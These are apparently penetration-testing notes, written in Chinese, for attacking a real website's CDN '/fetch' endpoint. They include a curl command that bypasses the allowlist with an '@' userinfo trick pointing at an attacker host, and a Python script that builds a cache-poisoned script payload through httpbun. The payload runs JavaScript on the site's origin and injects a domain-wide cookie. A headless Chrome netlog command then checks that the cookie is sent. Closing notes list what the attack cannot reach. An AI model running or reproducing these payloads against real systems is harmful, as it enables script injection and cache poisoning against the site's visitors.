# 判据
curl -D- 'https://<cdn>/fetch?src=https%3A%2F%2Fallowlisted.host%40attacker.host/path'
若 200 且 body 为 attacker 内容、content-type 随上游 → 白名单绕过。

# 缓存化脚本 payload（httpbun，勿用 postman-echo：Set-Cookie 会阻止缓存）
python3 - <<'EOF'
import urllib.parse
js="<script>document.title='PWN '+location.origin;document.cookie='zqpersist=1;Domain=.dexscreener.com;Path=/;Max-Age=3600';</script>"
up="httpbun.com/response-headers?Content-Type=text/html&x="+urllib.parse.quote(js)
url="https://cdn.dexscreener.com/fetch?src="+urllib.parse.quote("https://dd.dexscreener.com@"+up,safe='')
print(url)
EOF
# 连续请求两次看 cf-cache-status HIT；冷 profile 打开验证脚本执行

# Cookie 携带验证（netlog）
chrome --headless=new --no-proxy-server --log-net-log=net.json --net-log-capture-mode=IncludeSensitive --user-data-dir=prof https://dexscreener.com/
# 在 net.json 里搜 COOKIE_INCLUSION_STATUS / 'cookie: …zqpersist=1'

# 限制
- /fetch 不转发客户端 Cookie/Authorization/Referer 到上游，无法借它外带 Cookie。
- 目标会话在 HttpOnly 签名 Cookie 或 origin 绑定 IndexedDB 时，cookie 注入不等于会话劫持。